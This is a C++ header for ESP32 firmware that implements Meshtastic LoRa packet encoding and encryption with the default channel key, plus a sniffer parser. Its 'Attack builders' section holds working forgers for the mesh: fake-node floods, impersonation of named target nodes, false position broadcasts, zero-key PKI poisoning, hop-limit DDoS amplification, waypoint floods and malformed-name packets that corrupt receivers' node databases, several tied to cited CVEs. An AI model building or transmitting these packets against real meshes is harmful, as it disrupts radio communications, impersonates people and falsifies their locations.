#ifndef __MESH_PROTO_H__
#define __MESH_PROTO_H__

// ============================================================
//  MeshProto.h - Meshtastic LoRa protocol primitives
//
//  Ported from PoisonMesh (PoisonMesh/include/meshtastic_proto.h,
//  meshtastic_packets.h, meshtastic_parser.h, meshtastic_freq.h).
//  Deliberately library-free apart from mbedtls AES (ships with the
//  ESP32 core and is already linked by Bruce): the protobuf encoding
//  is hand-rolled wire format, no nanopb.
//
//  Packet layout on air (Meshtastic LoRa, 2.7.x):
//    16 byte header  to/from/id/flags/channel/next_hop/relay_node
//    AES-CTR(payload) with the channel PSK (default public PSK here)
//    payload = protobuf Data { portnum, bytes payload }
// ============================================================

#include <stddef.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>

#ifdef MESH_HOST_TEST
// Host build: harness provides meshRand(); mesh_crypt_payload is
// compiled out (see below) and tested through real mbedtls instead.
uint32_t meshRand();
#else
#include <esp_random.h>
#define meshRand() esp_random()
#endif

// ---- Protocol constants -----------------------------------
#define MESH_BROADCAST_ADDR 0xFFFFFFFFUL
#define MESH_DEFAULT_HOP_LIMIT 7
#define MESH_MAX_HOP_LIMIT 7
#define MESH_HEADER_SIZE 16

// ---- Port numbers (Data.portnum) --------------------------
#define PORTNUM_TEXT_MESSAGE 1
#define PORTNUM_POSITION 3
#define PORTNUM_NODEINFO 4
#define PORTNUM_WAYPOINT 250

// ---- Modem presets (order = Meshtastic official order) ----
struct MeshPreset {
    const char *name;
    float bwKHz;
    uint8_t sf;
    uint8_t cr; // 5 = 4/5 ... 8 = 4/8
};

static const MeshPreset MESH_PRESETS[] = {
    {"ShortTurbo",   500.0f,  7, 5},
    {"ShortFast",    250.0f,  7, 5},
    {"ShortSlow",    250.0f,  8, 6},
    {"MediumFast",   250.0f,  9, 7},
    {"MediumSlow",   250.0f, 10, 7},
    {"LongFast",     250.0f, 11, 8}, // default
    {"LongModerate", 125.0f, 11, 8},
    {"LongSlow",     125.0f, 12, 8},
    {"VeryLongSlow",  62.5f, 12, 8},
};
static const uint8_t MESH_NUM_PRESETS = sizeof(MESH_PRESETS) / sizeof(MESH_PRESETS[0]);
#define MESH_PRESET_LONGFAST 5

// Channel hash per preset with the default PSK (getHash() of
// meshtastic/firmware src/mesh/Channels.cpp). Nodes drop packets
// whose channel hash does not match any of their channels.
static const uint8_t MESH_CHANNEL_HASHES[] = {
    0x0E, // ShortTurbo
    0x70, // ShortFast
    0x77, // ShortSlow
    0x1F, // MediumFast
    0x18, // MediumSlow
    0x08, // LongFast (default)
    0x09, // LongModerate
    0x0F, // LongSlow
    0x37, // VeryLongSlow
};

static inline uint8_t mesh_channel_hash(uint8_t preset_idx) {
    if (preset_idx >= sizeof(MESH_CHANNEL_HASHES)) return 0x08;
    return MESH_CHANNEL_HASHES[preset_idx];
}

// ---- HardwareModel ids (mesh.proto) for varied fake nodes --
static const uint32_t MESH_HW_MODEL_IDS[] = {4, 5, 9, 10, 13, 43, 2, 1, 3, 16, 7, 25};
static const uint8_t MESH_HW_MODEL_COUNT = sizeof(MESH_HW_MODEL_IDS) / sizeof(MESH_HW_MODEL_IDS[0]);

static inline uint32_t mesh_random_node_id() {
    uint32_t id = meshRand();
    if (id == 0 || id == MESH_BROADCAST_ADDR) id = 0xDEADBEEF;
    return id;
}
static inline uint32_t mesh_random_hw_model() { return MESH_HW_MODEL_IDS[meshRand() % MESH_HW_MODEL_COUNT]; }

// ============================================================
//  ProtoWriter - minimal protobuf wire-format encoder
// ============================================================
class ProtoWriter {
public:
    uint8_t *buf;
    size_t cap;
    size_t pos;

    ProtoWriter(uint8_t *buffer, size_t capacity) : buf(buffer), cap(capacity), pos(0) {}

    size_t size() const { return pos; }
    bool ok() const { return pos <= cap; }

    bool write_varint(uint64_t val) {
        do {
            if (pos >= cap) return false;
            uint8_t b = val & 0x7F;
            val >>= 7;
            if (val) b |= 0x80;
            buf[pos++] = b;
        } while (val);
        return true;
    }

    bool write_tag(uint32_t field_number, uint8_t wire_type) {
        return write_varint(((uint64_t)field_number << 3) | wire_type);
    }

    bool write_field_uint32(uint32_t field, uint32_t val) {
        if (val == 0) return true; // default -> not serialized
        return write_tag(field, 0) && write_varint(val);
    }

    bool write_field_int32(uint32_t field, int32_t val) {
        if (val == 0) return true;
        return write_tag(field, 0) && write_varint((uint64_t)(uint32_t)val);
    }

    bool write_field_bytes(uint32_t field, const uint8_t *data, size_t len) {
        if (len == 0) return true;
        if (!write_tag(field, 2)) return false;
        if (!write_varint(len)) return false;
        if (pos + len > cap) return false;
        memcpy(buf + pos, data, len);
        pos += len;
        return true;
    }

    bool write_field_string(uint32_t field, const char *str) {
        return write_field_bytes(field, (const uint8_t *)str, strlen(str));
    }

    // fixed32/sfixed32 (wire type 5)
    bool write_field_fixed32(uint32_t field, uint32_t val) {
        if (!write_tag(field, 5)) return false;
        if (pos + 4 > cap) return false;
        memcpy(buf + pos, &val, 4);
        pos += 4;
        return true;
    }
};

// ============================================================
//  16 byte Meshtastic LoRa packet header
// ============================================================
struct __attribute__((packed)) MeshPacketHeader {
    uint32_t to;
    uint32_t from;
    uint32_t id;
    uint8_t flags;      // bits 0-2 hop_limit, 3 want_ack, 5-7 hop_start
    uint8_t channel;    // channel hash
    uint8_t next_hop;
    uint8_t relay_node;
};

static inline void mesh_fill_header(
    MeshPacketHeader &hdr, uint32_t from, uint32_t to,
    uint8_t hop_limit = MESH_DEFAULT_HOP_LIMIT, bool want_ack = false,
    uint8_t channel_hash = 0x08
) {
    memset(&hdr, 0, sizeof(hdr));
    hdr.to = to;
    hdr.from = from;
    hdr.id = meshRand();
    hdr.flags = (hop_limit & 0x07) | (want_ack ? 0x08 : 0x00) | ((hop_limit & 0x07) << 5);
    hdr.channel = channel_hash;
    hdr.relay_node = (uint8_t)(from & 0xFF);
}

// ============================================================
//  AES-CTR payload encryption (Meshtastic default channel PSK)
//
//  PSK "AQ==" expanded (AES-CMAC of 0x01 x16) - the key of every
//  default public Meshtastic channel. Nonce layout matches
//  CryptoEngine::initNonce: packetId (8B LE) + fromNode (4B LE) + 0.
//  Without this, nodes silently discard the packet.
//  Host tests supply a shim mbedtls/aes.h and link libmbedcrypto.
// ============================================================
#include <mbedtls/aes.h>

static const uint8_t MESH_DEFAULT_PSK[16] = {
    0xd4, 0xf1, 0xbb, 0x3a, 0x20, 0x29, 0x07, 0x59,
    0xf0, 0xbc, 0xff, 0xab, 0xcf, 0x4e, 0x69, 0x01
};

static inline void mesh_crypt_payload(
    uint8_t *payload, size_t len, uint32_t packet_id, uint32_t from_node
) {
    if (len == 0) return;

    uint8_t nonce[16] = {0};
    for (int i = 0; i < 4; i++) {
        nonce[i] = (packet_id >> (8 * i)) & 0xFF;
        nonce[8 + i] = (from_node >> (8 * i)) & 0xFF;
    }

    mbedtls_aes_context aes;
    mbedtls_aes_init(&aes);
    mbedtls_aes_setkey_enc(&aes, MESH_DEFAULT_PSK, 128);

    uint8_t stream_block[16] = {0};
    size_t nc_off = 0;
    mbedtls_aes_crypt_ctr(&aes, len, &nc_off, nonce, stream_block, payload, payload);

    mbedtls_aes_free(&aes);
}

// ============================================================
//  Packet builders
// ============================================================
struct MeshTxPacket {
    uint8_t data[256];
    size_t len;
    bool valid;
};

// Data { portnum=1, payload=2 }
static inline size_t mesh_build_data(
    uint8_t *out, size_t out_cap, uint32_t portnum,
    const uint8_t *payload, size_t payload_len
) {
    ProtoWriter w(out, out_cap);
    w.write_field_uint32(1, portnum);
    w.write_field_bytes(2, payload, payload_len);
    return w.ok() ? w.size() : 0;
}

// header + Data(payload encrypted with the default channel PSK)
static inline MeshTxPacket mesh_build_packet(
    uint32_t from, uint32_t to, uint32_t portnum,
    const uint8_t *payload, size_t payload_len,
    uint8_t hop_limit = MESH_DEFAULT_HOP_LIMIT, uint8_t channel_hash = 0x08
) {
    MeshTxPacket pkt;
    pkt.valid = false;
    pkt.len = 0;
    if (MESH_HEADER_SIZE + payload_len + 4 > sizeof(pkt.data)) return pkt;

    MeshPacketHeader hdr;
    mesh_fill_header(hdr, from, to, hop_limit, false, channel_hash);
    memcpy(pkt.data, &hdr, MESH_HEADER_SIZE);

    size_t data_len = mesh_build_data(
        pkt.data + MESH_HEADER_SIZE, sizeof(pkt.data) - MESH_HEADER_SIZE,
        portnum, payload, payload_len);
    if (data_len == 0) return pkt;

    mesh_crypt_payload(pkt.data + MESH_HEADER_SIZE, data_len, hdr.id, hdr.from);

    pkt.len = MESH_HEADER_SIZE + data_len;
    pkt.valid = true;
    return pkt;
}

// ---- User { id=1, long_name=2, short_name=3, macaddr=4,
//             hw_model=5, role=7 } ---------------------------
static inline size_t proto_build_user(
    uint8_t *out, size_t cap, uint32_t node_id,
    const char *long_name, const char *short_name, uint32_t hw_model,
    const uint8_t *public_key = nullptr, size_t pubkey_len = 0
) {
    char id_str[12];
    snprintf(id_str, sizeof(id_str), "!%08x", (unsigned)node_id);

    uint8_t mac[6] = {
        0x00, 0x11,
        (uint8_t)(node_id >> 24), (uint8_t)(node_id >> 16),
        (uint8_t)(node_id >> 8), (uint8_t)node_id
    };

    ProtoWriter w(out, cap);
    w.write_field_string(1, id_str);
    w.write_field_string(2, long_name);
    w.write_field_string(3, short_name);
    w.write_field_bytes(4, mac, 6);
    w.write_field_uint32(5, hw_model);
    w.write_field_uint32(7, 1); // role = CLIENT
    if (public_key && pubkey_len > 0) w.write_field_bytes(8, public_key, pubkey_len);
    return w.ok() ? w.size() : 0;
}

// User with raw (non strlen-encoded) names: injects broken UTF-8 /
// NUL bytes that poison receiver NodeDBs (CVE-2026-42566 pattern).
// long_name max 40 B, short_name max 4 B or nanopb drops the packet.
static inline size_t make_malformed_owner(char *out, size_t cap) {
    static const uint8_t BAD_SEQ[] = {
        0xC3, 0x80,              // orphan continuation byte
        0xE2, 0x80,              // truncated 3-byte sequence
        'N', 'u', 'l', 'l',
        0x00,
        ' ', ' ',
    };
    size_t n = sizeof(BAD_SEQ);
    if (n > cap) n = cap;
    if (n == 0) { out[0] = ' '; return 1; }
    memcpy(out, BAD_SEQ, n);
    return n;
}

static inline size_t proto_build_user_malformed(
    uint8_t *out, size_t cap, uint32_t node_id,
    const uint8_t *long_name, size_t long_len,
    const uint8_t *short_name, size_t short_len, uint32_t hw_model
) {
    char id_str[12];
    snprintf(id_str, sizeof(id_str), "!%08x", (unsigned)node_id);

    uint8_t mac[6] = {
        0x00, 0x11,
        (uint8_t)(node_id >> 24), (uint8_t)(node_id >> 16),
        (uint8_t)(node_id >> 8), (uint8_t)node_id
    };

    ProtoWriter w(out, cap);
    w.write_field_string(1, id_str);
    if (long_name && long_len > 0) w.write_field_bytes(2, long_name, long_len);
    if (short_name && short_len > 0) w.write_field_bytes(3, short_name, short_len);
    w.write_field_bytes(4, mac, 6);
    w.write_field_uint32(5, hw_model);
    w.write_field_uint32(7, 1);
    return w.ok() ? w.size() : 0;
}

// ---- Position { latitude_i=1 sfixed32, longitude_i=2 sfixed32,
//                 altitude=3 int32, time=4 fixed32,
//                 location_source=5, precision_bits=23 } ------
static inline size_t proto_build_position(
    uint8_t *out, size_t cap, float lat, float lon, int32_t alt_m,
    uint32_t timestamp
) {
    int32_t lat_i = (int32_t)(lat * 1e7f);
    int32_t lon_i = (int32_t)(lon * 1e7f);

    ProtoWriter w(out, cap);
    w.write_field_fixed32(1, (uint32_t)lat_i);
    w.write_field_fixed32(2, (uint32_t)lon_i);
    if (alt_m != 0) w.write_field_int32(3, alt_m);
    w.write_field_fixed32(4, timestamp);
    w.write_field_uint32(5, 1);  // LOC_MANUAL
    w.write_field_uint32(23, 32);
    return w.ok() ? w.size() : 0;
}

// ---- Waypoint { id=1, latitude_i=2, longitude_i=3, expire=4,
//                 name=5, description=6 } --------------------
static inline size_t proto_build_waypoint(
    uint8_t *out, size_t cap, float lat, float lon,
    const char *name, const char *description, uint32_t expire
) {
    int32_t lat_i = (int32_t)(lat * 1e7f);
    int32_t lon_i = (int32_t)(lon * 1e7f);

    ProtoWriter w(out, cap);
    w.write_field_uint32(1, meshRand() & 0xFFFF);
    w.write_field_int32(2, lat_i);
    w.write_field_int32(3, lon_i);
    if (expire > 0) w.write_field_uint32(4, expire);
    w.write_field_string(5, name);
    if (description && strlen(description) > 0) w.write_field_string(6, description);
    return w.ok() ? w.size() : 0;
}

// ============================================================
//  Attack builders (from PoisonMesh / DarkMesh)
// ============================================================

// Flood: brand new random node each call (NodeInfo only, like PoisonMesh)
static inline MeshTxPacket attack_flood_node(uint32_t attacker_id, uint8_t ch_hash = 0x08) {
    (void)attacker_id;
    uint32_t fake_id = mesh_random_node_id();

    char long_name[24], short_name[5];
    snprintf(long_name, sizeof(long_name), "Node-%04X", (unsigned)(uint16_t)fake_id);
    snprintf(short_name, sizeof(short_name), "%04X", (unsigned)(uint16_t)fake_id);

    uint8_t user_buf[128];
    size_t user_len = proto_build_user(
        user_buf, sizeof(user_buf), fake_id, long_name, short_name, mesh_random_hw_model());
    if (user_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    return mesh_build_packet(
        fake_id, MESH_BROADCAST_ADDR, PORTNUM_NODEINFO, user_buf, user_len,
        MESH_DEFAULT_HOP_LIMIT, ch_hash);
}

// Namechange: rename an existing node (spoof its User)
static inline MeshTxPacket attack_namechange(
    uint32_t attacker_id, uint32_t target_id,
    const char *long_name, const char *short_name, uint8_t ch_hash = 0x08
) {
    (void)attacker_id;
    uint8_t user_buf[128];
    size_t user_len = proto_build_user(
        user_buf, sizeof(user_buf), target_id, long_name, short_name, mesh_random_hw_model());
    if (user_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    return mesh_build_packet(
        target_id, MESH_BROADCAST_ADDR, PORTNUM_NODEINFO, user_buf, user_len,
        MESH_DEFAULT_HOP_LIMIT, ch_hash);
}

// Position poison: broadcast a fake position as the target node
static inline MeshTxPacket attack_position_poison(
    uint32_t attacker_id, uint32_t target_id,
    float fake_lat, float fake_lon, int32_t fake_alt,
    uint32_t timestamp, uint8_t ch_hash = 0x08
) {
    (void)attacker_id;
    uint8_t pos_buf[64];
    size_t pos_len = proto_build_position(pos_buf, sizeof(pos_buf), fake_lat, fake_lon, fake_alt, timestamp);
    if (pos_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    return mesh_build_packet(
        target_id, MESH_BROADCAST_ADDR, PORTNUM_POSITION, pos_buf, pos_len,
        MESH_DEFAULT_HOP_LIMIT, ch_hash);
}

// PKI poison (CVE-2025-55293): NodeInfo with a 32 byte zero key
// makes clients flag the target as insecure / wipe its key.
static inline MeshTxPacket attack_pki_poison(
    uint32_t attacker_id, uint32_t target_id,
    const char *long_name, const char *short_name, uint8_t ch_hash = 0x08
) {
    (void)attacker_id;
    uint8_t empty_key[32] = {0};

    uint8_t user_buf[128];
    size_t user_len = proto_build_user(
        user_buf, sizeof(user_buf), target_id, long_name, short_name,
        4 /* TBEAM */, empty_key, 32);
    if (user_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    return mesh_build_packet(
        target_id, MESH_BROADCAST_ADDR, PORTNUM_NODEINFO, user_buf, user_len,
        MESH_DEFAULT_HOP_LIMIT, ch_hash);
}

// DDoS amplification (CVE-2024-51500): from=0xFFFFFFFF + max hop
// limit; every receiving node re-broadcasts the packet.
static inline MeshTxPacket attack_ddos_amplification(uint32_t attacker_id) {
    (void)attacker_id;
    const char *msg = "x";
    uint8_t data_buf[16];
    size_t data_len = mesh_build_data(
        data_buf, sizeof(data_buf), PORTNUM_TEXT_MESSAGE, (const uint8_t *)msg, 1);
    if (data_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    MeshTxPacket pkt;
    pkt.valid = false;
    pkt.len = 0;

    MeshPacketHeader hdr;
    mesh_fill_header(hdr, 0xFFFFFFFF, MESH_BROADCAST_ADDR, MESH_MAX_HOP_LIMIT, false, 0x08);
    memcpy(pkt.data, &hdr, MESH_HEADER_SIZE);
    if (MESH_HEADER_SIZE + data_len > sizeof(pkt.data)) return pkt;
    memcpy(pkt.data + MESH_HEADER_SIZE, data_buf, data_len);
    pkt.len = MESH_HEADER_SIZE + data_len;
    pkt.valid = true;
    return pkt;
}

// Waypoint flood: random waypoints, high expire
static inline MeshTxPacket attack_waypoint_flood(uint32_t attacker_id, uint8_t ch_hash = 0x08) {
    (void)attacker_id;
    float lat = ((float)(meshRand() % 16000000) / 100000.0f) - 80.0f;
    float lon = ((float)(meshRand() % 36000000) / 100000.0f) - 180.0f;

    uint8_t wp_buf[96];
    size_t wp_len = proto_build_waypoint(wp_buf, sizeof(wp_buf), lat, lon, "DM", "PoisonMesh", 0xFFFFFFFF);
    if (wp_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    return mesh_build_packet(
        mesh_random_node_id(), MESH_BROADCAST_ADDR, PORTNUM_WAYPOINT, wp_buf, wp_len,
        MESH_DEFAULT_HOP_LIMIT, ch_hash);
}

// Malformed name broadcast (NullMeshGrow)
static inline MeshTxPacket attack_malformed_name(uint32_t attacker_id, uint8_t ch_hash = 0x08) {
    (void)attacker_id;
    uint32_t fake_id = mesh_random_node_id();

    uint8_t long_buf[40], short_buf[4];
    size_t long_len = make_malformed_owner((char *)long_buf, sizeof(long_buf));
    size_t short_len = make_malformed_owner((char *)short_buf, sizeof(short_buf));

    uint8_t user_buf[160];
    size_t user_len = proto_build_user_malformed(
        user_buf, sizeof(user_buf), fake_id, long_buf, long_len, short_buf, short_len,
        mesh_random_hw_model());
    if (user_len == 0) { MeshTxPacket p; p.valid = false; p.len = 0; return p; }

    return mesh_build_packet(
        fake_id, MESH_BROADCAST_ADDR, PORTNUM_NODEINFO, user_buf, user_len,
        MESH_DEFAULT_HOP_LIMIT, ch_hash);
}

// ============================================================
//  RX parser (from meshtastic_parser.h) - sniffer support
// ============================================================
class ProtoReader {
public:
    const uint8_t *buf;
    size_t len;
    size_t pos;

    ProtoReader(const uint8_t *b, size_t l) : buf(b), len(l), pos(0) {}

    bool at_end() const { return pos >= len; }

    bool read_varint(uint64_t &val) {
        val = 0;
        int shift = 0;
        while (pos < len) {
            uint8_t b = buf[pos++];
            val |= (uint64_t)(b & 0x7F) << shift;
            if (!(b & 0x80)) return true;
            shift += 7;
            if (shift >= 64) return false;
        }
        return false;
    }

    bool read_fixed32(uint32_t &val) {
        if (pos + 4 > len) return false;
        val = (uint32_t)buf[pos]
            | ((uint32_t)buf[pos + 1] << 8)
            | ((uint32_t)buf[pos + 2] << 16)
            | ((uint32_t)buf[pos + 3] << 24);
        pos += 4;
        return true;
    }

    bool read_tag(uint32_t &field, uint8_t &wire_type) {
        uint64_t tag_val;
        if (!read_varint(tag_val)) return false;
        field = (uint32_t)(tag_val >> 3);
        wire_type = (uint8_t)(tag_val & 0x07);
        return field > 0;
    }

    bool skip_field(uint8_t wire_type) {
        uint64_t tmp;
        switch (wire_type) {
            case 0: return read_varint(tmp);
            case 1: if (pos + 8 > len) return false; pos += 8; return true;
            case 2: {
                if (!read_varint(tmp)) return false;
                if (pos + tmp > len) return false;
                pos += (size_t)tmp;
                return true;
            }
            case 5: if (pos + 4 > len) return false; pos += 4; return true;
            default: return false;
        }
    }

    bool read_bytes(uint8_t *out, size_t out_cap, size_t &out_len) {
        uint64_t sz;
        if (!read_varint(sz)) return false;
        if (sz > out_cap || pos + sz > len) { pos += sz; out_len = 0; return false; }
        memcpy(out, buf + pos, (size_t)sz);
        out_len = (size_t)sz;
        pos += (size_t)sz;
        return true;
    }

    bool read_string(char *out, size_t out_cap) {
        uint64_t sz;
        if (!read_varint(sz)) return false;
        if (out_cap == 0) return false;
        size_t copy = (sz < out_cap - 1) ? (size_t)sz : out_cap - 1;
        memcpy(out, buf + pos, copy);
        out[copy] = '\0';
        pos += (size_t)sz;
        return true;
    }
};

struct DiscoveredNode {
    uint32_t node_id;
    char long_name[40];
    char short_name[5];
    float lat;
    float lon;
    int32_t alt;
    uint8_t public_key[32];
    uint8_t pubkey_len;
    bool has_position;
    bool has_pubkey;
};

static inline bool mesh_parse_header(const uint8_t *data, size_t len, MeshPacketHeader &hdr) {
    if (len < MESH_HEADER_SIZE) return false;
    memcpy(&hdr, data, MESH_HEADER_SIZE);
    return true;
}

struct MeshData {
    uint32_t portnum;
    uint8_t payload[237];
    size_t payload_len;
};

static inline bool mesh_parse_data(const uint8_t *data, size_t len, MeshData &out) {
    if (len < MESH_HEADER_SIZE) return false;

    ProtoReader r(data + MESH_HEADER_SIZE, len - MESH_HEADER_SIZE);
    out.portnum = 0;
    out.payload_len = 0;

    while (!r.at_end()) {
        uint32_t field; uint8_t wtype;
        if (!r.read_tag(field, wtype)) break;
        if (field == 1 && wtype == 0) {
            uint64_t v; r.read_varint(v);
            out.portnum = (uint32_t)v;
        } else if (field == 2 && wtype == 2) {
            r.read_bytes(out.payload, sizeof(out.payload), out.payload_len);
        } else {
            r.skip_field(wtype);
        }
    }
    return out.portnum != 0;
}

static inline bool mesh_parse_user(const uint8_t *payload, size_t len, DiscoveredNode &node) {
    memset(&node, 0, sizeof(node));
    ProtoReader r(payload, len);
    while (!r.at_end()) {
        uint32_t field; uint8_t wtype;
        if (!r.read_tag(field, wtype)) break;
        switch (field) {
            case 2: r.read_string(node.long_name, sizeof(node.long_name)); break;
            case 3: r.read_string(node.short_name, sizeof(node.short_name)); break;
            case 8: {
                size_t klen;
                if (r.read_bytes(node.public_key, 32, klen)) {
                    node.pubkey_len = (uint8_t)klen;
                    node.has_pubkey = (klen > 0);
                }
                break;
            }
            default: r.skip_field(wtype); break;
        }
    }
    return strlen(node.long_name) > 0;
}

static inline bool mesh_parse_position(const uint8_t *payload, size_t len, DiscoveredNode &node) {
    ProtoReader r(payload, len);
    int32_t lat_i = 0, lon_i = 0;

    while (!r.at_end()) {
        uint32_t field; uint8_t wtype;
        if (!r.read_tag(field, wtype)) break;
        uint64_t v; uint32_t fx;
        switch (field) {
            case 1:
                if (wtype == 5 && r.read_fixed32(fx)) { lat_i = (int32_t)fx; }
                else { r.skip_field(wtype); }
                break;
            case 2:
                if (wtype == 5 && r.read_fixed32(fx)) { lon_i = (int32_t)fx; }
                else { r.skip_field(wtype); }
                break;
            case 3: r.read_varint(v); node.alt = (int32_t)(uint32_t)v; break;
            default: r.skip_field(wtype); break;
        }
    }

    if (lat_i == 0 && lon_i == 0) return false;
    node.lat = (float)lat_i / 1e7f;
    node.lon = (float)lon_i / 1e7f;
    node.has_position = true;
    return true;
}

#endif // __MESH_PROTO_H__
